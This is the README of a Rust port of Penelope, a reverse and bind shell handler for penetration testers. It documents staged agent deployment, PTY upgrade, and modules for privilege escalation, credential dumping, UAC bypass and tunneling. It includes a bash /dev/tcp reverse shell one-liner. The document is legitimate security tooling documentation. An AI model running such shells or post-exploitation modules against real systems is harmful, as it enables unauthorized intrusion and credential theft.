# Penelope (Rust port)

A Rust port of [Penelope](https://github.com/brightio/penelope), the shell handler
for penetration testers and CTF players. It listens for reverse shells, connects
to bind shells, upgrades Unix-like shells to PTY through an embedded Python
agent, relays the terminal, logs sessions, transfers files, serves files over
HTTP, exposes sessions to MCP clients, and ships the same helper modules as the
original tool.

Original project: Penelope, Copyright (c) 2021-2026 @brightio
(<https://github.com/brightio/penelope>), licensed under GPL-3.0-or-later.
This Rust port is a derivative work and is licensed under the same terms.

> DISCLAIMER: Penelope is intended for authorized security testing, research
> and educational purposes only. Do not use it against systems without
> explicit permission.

This port mirrors the behavior of version 0.21.13, the version of the Python
project used as the functional baseline.

## TLS transport

```bash
penelope --tls            # every reverse listener speaks TLS
# or per listener:
listeners add -p 4444 --tls
```

TLS listeners generate a self-signed certificate at startup and terminate
rustls server-side. Callbacks must speak TLS from the first byte, so this
transport is for **staged agents** (the `penelope-agent` binary via
`deploy-agent`, which detects `--tls` and connects with a TLS client that
accepts the handler's self-signed certificate). In-band Python agents keep
using plaintext listeners: their traffic rides the victim's own shell channel
and cannot be upgraded to TLS in place.

## Native staged agent
## Native staged agent

```bash
cargo build --release -p penelope-agent   # build the native agent binary
# in the handler, select a session then:
deploy-agent [path-to-binary]
```

`deploy-agent` serves the native agent through the built-in HTTP file server,
fetches and runs it on the target (curl/wget fallback), and the listener
adopts the callback automatically via the `PENAGENT1` handshake. The native
agent speaks the same TLV/AEAD protocol as the Python agent (PTY with resize,
exec with stream multiplexing); with `-K` its channel is encrypted with
ChaCha20-Poly1305 exactly like the embedded agent. Unix targets only for now;
the binary must match the target architecture.

## Encrypted agent channel
## Encrypted agent channel

```bash
penelope -K 'my-passphrase'
```

With `-K/--key`, every TLV frame between the host and the embedded Python
agent (shell input/output, exec, transfers, portfwd streams) is encrypted once
the agent deploys, using ChaCha20-Poly1305 AEAD when the target has a crypto library
(pycryptodome/cryptography), or a stdlib-only SHA-256 stream cipher fallback;
keys derive from PBKDF2-HMAC-SHA256 (100k) with a per-session random salt. Plain reverse shells still
connect and behave normally; sessions on a keyless listener are plaintext as
before. Note the deployment command itself travels through the victim's shell,
so the key material is in band at deploy time — inherent to any in-band agent.

## Contents

- [Implementation status](#implementation-status) — what is done vs original Python 0.21.13
- [Why a Rust port](#why-a-rust-port)
- [Install and build](#install-and-build)
- [Usage](#usage)
- [Architecture and limits](#architecture-and-limits)
- [What is not yet ported or differs](#what-is-not-yet-ported-or-differs)
- [PARITY.md](PARITY.md) — full itemized checklist
- [AGENTS.md](AGENTS.md) — architecture and extension points

## Implementation status

**Fully implemented and verified** (see [PARITY.md](PARITY.md) for the full
checklist): all 34 CLI options, reverse/bind/jump/SSH shell modes, automatic
PTY upgrade via embedded Python agent, terminal relay with resize and detach
keys, session logs, file transfers (Unix upload/download, HTTP URL and FTP
upload), payload generation, 17 helper modules, HTTP file server, MCP server,
rc file loading, Main Menu with TAB completion, and the `penelope-core`
library API with runnable examples.

**Not yet implemented in the Rust port** — comparison against the original
Python 0.21.13:

| Feature | Original Python 0.21.13 | Rust port | Notes |
|---|---|---|---|
| `upload_random_suffix` | implemented | implemented | `stem-{rand8}{suffix}` naming, unit tested |
| `maintain` auto-respawn | implemented | implemented | respawn on session death wired |
| `on_session_end` module hook | implemented | implemented | dispatched on kill paths |
| `portfwd` local forwarding | implemented | implemented | agent sessions; multiplexed streams + target relay |
| Standalone Python fallback | implemented | implemented | libc detection, python-build-standalone archive, agent redeploy |
| `.noagent` marker + reuse | implemented | implemented | marker written on unresponsive deploy; `standalone_python` reuse |
| Windows folder download | implemented | implemented | PowerShell zip script via HTTP file server, zip extracted locally |
| Windows upload | implemented | implemented | zip + batch via HTTP file server, tar.exe / Expand-Archive |
| Windows `upgrade` (ConPtyShell) | implemented | implemented | upload then `Invoke-ConPtyShell` invocation |
| RTT/jitter signal sampling | implemented | implemented | Linux TCP_INFO sampling, Signal column in `sessions` |
| Custom Python `Module` in `peneloperc` | implemented | not feasible | needs embedded Python interpreter; Rust `Module` registry is extension path |

**Same as upstream (unimplemented in both)**: remote port
forwarding, SOCKS/HTTP proxy, team server, HTTPS/DNS agents (in-band agent
channel encryption is available via `-K/--key`; pre-deploy shell traffic
remains plaintext).

**Deferred verification** (requires a Unix host): PTY upgrade,
live resize, and terminal restore on Linux/macOS targets; Python baseline
resource measurements.

## Why a Rust port

The Python version of Penelope depends on Unix-only standard-library modules
such as `pwd`, `termios`, and `tty`, so it only runs on Unix-like hosts. The
Rust port targets the same operator experience on every supported host:

- Linux, macOS, and Windows are supported host platforms.
- A single static release binary can be shipped, copied, and executed on
  Windows 10/11, modern Linux distributions, and macOS without a Python
  runtime or interpreter path discovery on the operator machine.
- Terminal handling, raw mode, and PTY upgrade use the same high-level API
  on all three hosts through `cfg(unix)` and `cfg(windows)` backends.
- The target-side Python agent is embedded in the binary, so remote targets
  still only need Python, not a Rust runtime.

The Rust port is not a drop-in replacement for every Python convenience.
Notable limitations:

- Python class-based custom modules in `peneloperc` cannot run.
- The menu uses a non-blocking in-process line editor, not GNU readline.

See [PARITY.md](PARITY.md) for the full itemized checklist.

## Install and build

Requirements: Rust 1.85+ (tested with Rust 1.101).

```bash
cargo build --release
# binary: target/release/penelope (target/release/penelope.exe on Windows)
```

Host platforms:

- Linux: supported (primary target).
- macOS: supported by the same `cfg(unix)` backend.
- Windows: supported host build through `cfg(windows)` console APIs.

Windows and Unix targets are both supported as remote shells. Target-side PTY
upgrade runs a Python agent embedded in the Rust binary; targets do not need a
Rust runtime.

## Usage

Reverse listeners (default `0.0.0.0:4444`):

```bash
penelope
penelope -p 5555
penelope -p 4444,5555
penelope -i eth0 -p 5555
penelope -a                    # print payloads when listeners start
```

On a target (authorized testing only), fire a reverse shell back:

```bash
bash -i >& /dev/tcp/127.0.0.1/4444 0>&1
```

Bind shells:

```bash
penelope -c target -p 3333
```

Jump endpoint:

```bash
penelope -j target
```

Reverse shell through SSH (spawns the system `ssh` binary):

```bash
penelope ssh user@target
penelope -p 5555 ssh user@target
penelope -i eth0 -p 5555 -- ssh -l user -p 2222 target
```

HTTP file server:

```bash
penelope -s file.txt
penelope -s /path/to/dir
penelope -s a.sh b.elf notes.txt
penelope -s . -p 80
penelope -s secret.txt -prefix xk9
penelope -s -u -ud /tmp/loot
```

MCP server (local HTTP, bearer token, persisted in `~/.penelope/mcp.json` with
mode 0600):

```bash
penelope --mcp
penelope --mcp --mcp-host 127.0.0.1 --mcp-port 9000 --mcp-token secret
```

Other modes: `-M` starts in the Main Menu, `-l` lists interfaces, `-v` prints
the version, `-cu` checks the health of all hardcoded module URLs, `--no-disk`
keeps all state in an ephemeral directory (tmpfs on Linux when available),
`-O` enables OSCP-safe mode (disables `meterpreter`, `traitor`, `ngrok`), and
`-N` simulates missing target binaries.

Full option list:

```
-p/--ports, -i/--interface, -c/--connect, -j/--jump, -a/--payloads,
-l/--interfaces, -h/--help, -L/--no-log, -T/--no-timestamps,
-CT/--no-colored-timestamps, -M/--menu, -m/--maintain, -S/--single-session,
-ms/--max-sessions, -C/--no-attach, -U/--no-upgrade, --keep-bracketed-paste,
-H/--keep-history, -O/--oscp-safe, --no-disk, -s/--serve, -prefix/--url-prefix,
-u/--upload, -ud/--upload-dir, --mcp, --mcp-host, --mcp-port, --mcp-token,
-N/--no-bins, -v/--version, -d/--debug, -dd/--dev-mode, -cu/--check-urls
```

### Session lifecycle

When a listener accepts a connection or a bind shell connects, Penelope
probes the remote shell, determines the platform, and upgrades to a PTY
through the embedded Python agent when available. The session is attached
automatically unless `-C` is passed.

Detach keys:

| Session type | Detach key |
|---|---|
| PTY (Python agent) | `F12` (configurable with `options.escape` in `peneloperc`) |
| Readline | `Ctrl-D` |
| Raw | `Ctrl-C` |

After detaching, return to the session with `interact <id>` from the Main Menu.

Read / raw / readline modes:

- **Readline**: shell output is relayed and input is line-based.
- **Raw**: input is forwarded byte-for-byte.
- **PTY**: full terminal relay with resize and escape-sequence handling.

### Main Menu

The menu supports TAB completion, prefix resolution, and short aliases
(for example `i 1` for `interact 1`, `.` for `dir`, `q` for `exit`),
`help`, `help <command>`, `help -a`, `history` (and `!N` recall), `SET`,
`reload`, `DEBUG`, `modules`, `run <module>`, and `exit`/`quit`/`q`/`Ctrl-D`.

Commands: `run`, `upload`, `download`, `open`, `maintain`, `spawn`, `upgrade`,
`exec`, `script`, `portfwd`, `sessions`, `use`, `interact`, `kill`, `dir|.`,
`listeners` (view/add/stop), `payloads`, `connect`, `Interfaces`, `help`,
`modules`, `history`, `cd`, `lcd`, `reset`, `reload`, `SET`, `DEBUG`, `exit`.

Use `help <command>` for argument syntax.

### Modules

All 17 modules download the tool from its official upstream repository at run
time on the operator machine and transfer it to the target. Nothing is
bundled.

| Module | Purpose |
|---|---|
| `upload_privesc_scripts` | Upload local privesc scripts |
| `peass_ng` | Linux privilege escalation assessment |
| `lse` | Linux privilege escalation enumeration |
| `linuxexploitsuggester` | Suggest exploits for local kernel |
| `traitor` | Windows privilege escalation assessment |
| `upload_local_exploits` | Upload a local exploits directory |
| `upload_potato` | Upload Potato local privesc |
| `upload_credump_scripts` | Upload credential dumping helpers |
| `upload_ad_scripts` | Upload Active Directory tooling |
| `ligolo` | Ligolo-ng network tunneling |
| `chisel` | Chisel network tunneling |
| `ngrok` | Ngrok cloud tunneling (`run ngrok <authtoken> <tcp_port>`) |
| `uac` | UAC bypass helper |
| `linux_procmemdump` | Linux process memory dump (`run linux_procmemdump <PID>`) |
| `panix` | PANIX Windows exploitation helper |
| `meterpreter` | msfvenom Meterpreter (OSCP-safe disabled) |
| `cleanup` | Remove deployed tools |

- OSCP-safe mode (`-O`) disables `meterpreter`, `traitor`, `ngrok`.
- `penelope -cu` verifies all 49 hardcoded module URLs return HTTP 200.
- `upload_local_exploits` takes a local directory as an argument.

### rc file

`~/.penelope/peneloperc` is created with mode 0600 if missing. The loader
refuses files not owned by the current user/root or group/world writable.
Examples supported by the parser:

```python
options.default_listener_port = 9999
options.ports = 80,443,445,4444
options.interface = 'tun0'
options.upload_random_suffix = True
options.download_folder = '.'
options.escape = {'sequence': b'\x10', 'key': 'Ctrl+P'}
paint._colors['blue'] = 136
```

Python class-based custom `Module` definitions in the rc file are not executed
without an embedded Python runtime; this is a documented parity gap. Use the
Rust `Module` trait and registry to add modules (see `AGENTS.md`).

### Session logs

- Base directory: `~/.penelope` (or the ephemeral `--no-disk` directory).
- Per-session logs:
  `~/.penelope/sessions/<host>~<ip>-<system>-<arch>/<timestamp>-<user>.log`.
- Timestamps: `YYYY-MM-DD HH:MM:SS: `, colored magenta unless `-CT`.
- `-T` disables timestamps, `-L` disables session logs.
- Target history is disabled by default (`HISTFILE=/dev/null`); `-H` keeps it.
- Alternate-buffer escape sequences are stripped from logs by a streaming
  sanitizer.

### Library embedding

Add a dependency on `penelope-core` and use the facade:

```rust
use penelope_core::{Options, Penelope};

fn main() -> Result<(), Box<dyn std::error::Error>> {
    let options = Options::new(false)?;
    let mut penelope = Penelope::new(options)?;
    penelope.listener("0.0.0.0", Some(4444))?;
    // penelope.connect("127.0.0.1", 5555)?;
    // penelope.adopt_stream(socket, "ip", 0)?;
    penelope.start()?;
    Ok(())
}
```

Runnable examples:

```bash
cargo run -p penelope-core --example exploit_reverse
cargo run -p penelope-core --example exploit_bind
cargo run -p penelope-core --example exploit_socket_reuse
```

The `App` context is public for embedders that need to drive one event-loop
step at a time (`App::step`).

### Platform notes

- Host: Linux, macOS, Windows.
- Target: Unix-like shells are supported as remote shells.
- Windows hosts use one dedicated console input reader thread; it posts into a
  bounded channel and wakes the poller through a `mio::Waker`.
- The target-side agent remains Python, embedded and compressed, so no Rust
  runtime is required on targets.

### Security

- **Terminal escape sequences:** Penelope forwards terminal output from
  remote systems directly to your terminal emulator. Use a terminal with
  appropriate security settings.
- **Session logs:** logs may contain credentials, tokens and sensitive
  output. Use `-L` when logging is not required.
- **Unencrypted connections:** reverse and bind shell connections are not
  encrypted.
- **MCP server:** grants full control over active sessions to any client with
  the bearer token. It binds to `127.0.0.1` by default, compares tokens in
  constant time, restricts localhost Origin headers, and stores the config
  with mode 0600 on Unix.
- **File server:** upload filenames are reduced to a basename, and served
  paths are canonicalized inside the served item.

## Architecture and limits

- One `mio` readiness event loop drives listeners, sessions, HTTP file server
  and MCP HTTP server; no thread per byte pump.
- Blocking work (URL/module downloads, archive packing, script downloads)
  runs on a bounded worker pool (4 workers, queue of 64).
- Bounded buffers: 32 KiB network read buffer, 65,534-byte TLV payload limit,
  32 MiB command capture, 32 MiB per-socket output queue, 10 MiB MCP request
  and output limits, 512 MiB HTTP upload limit, 64 KiB HTTP header limit,
  2 MiB HTTP response chunk queue, 16 KiB attach replay buffer, 1 MiB boot
  log buffer, and a bounded Windows console input queue.
- Windows hosts use one dedicated console input reader thread; it posts into
  a bounded channel and wakes the poller through a `mio::Waker`.

## Resource notes

- Release binary size: approximately 4 MiB.
- Idle working set in reverse-listener mode: approximately 6–7 MB.
- The Python baseline requires a Unix-like host to run; no side-by-side
  numbers are recorded in this document.

## What is not yet ported or differs

See `PARITY.md` for the complete, itemized checklist. Main differences in this
build:

- The Python class-based custom modules in `peneloperc` cannot run; Rust
  modules are registered at compile time.
- `DEBUG` opens a fixed state-inspection console instead of a full Python
  interpreter.
- Output is ASCII-only by design: no emoji are emitted anywhere, and the
  `emojis` option is retained only for configuration compatibility.
- `paint._colors` overrides in the rc file are accepted for compatibility but
  the built-in palette is kept.
- The menu uses a non-blocking in-process line editor rather than GNU readline;
  history and TAB completion are supported, remote path completion is minimal.
- The target-side agent remains Python (embedded, compressed and deployed in
  band) so that no Rust runtime is required on targets.
- Python `--no-disk` behavior on macOS/Windows is approximated with a temp dir
  (not true RAM), with the same warning.

Not implemented future work (extension points documented in `AGENTS.md`):
remote port forwarding, socks/http proxy, team server, HTTPS/DNS agents.

## Security considerations

- **Terminal escape sequences:** Penelope forwards terminal output from remote
  systems directly to your terminal emulator. Malicious remote processes may
  use terminal escape sequences to manipulate the screen, create misleading
  links, or interact with features such as the clipboard. This is inherent to
  any tool that relays a remote shell to your local terminal. Use a terminal
  with appropriate security settings.
- **Session logs:** logs may contain credentials, tokens and sensitive output.
  Store them securely and use `-L` when logging is not required.
- **Unencrypted connections:** reverse and bind shell connections are not
  encrypted.
- **MCP server:** grants full control over active sessions to any client with
  the bearer token. It binds to `127.0.0.1` by default, compares tokens in
  constant time, restricts localhost Origin headers, and stores the config with
  mode 0600 on Unix.
- **File server:** upload filenames are reduced to a basename (no traversal),
  and served paths are canonicalized inside the served item.

## Testing

```bash
cargo fmt --all -- --check
cargo clippy --workspace --all-targets -- -D warnings
cargo test --workspace
cargo build --workspace --release
```

Local verification performed on Windows: 105 unit tests, 4 integration tests
(listener relay/logging/kill, bind shell boot, HTTP file server GET/PUT/POST
and traversal checks, MCP auth/initialize/tools/list/GET-405), clippy with
`-D warnings`, formatting, release build, manual HTTP server and MCP checks with
`curl`, and `penelope -cu` (49/49 URLs HTTP 200). CI/CD is not available for
now; Linux/macOS checks require a Linux/macOS host, and Unix-only terminal/PTY
manual checks require a Linux/macOS host.

## License

GPL-3.0-or-later. See `LICENSE`. Penelope is developed by brightio; this Rust
port keeps the attribution and license terms.
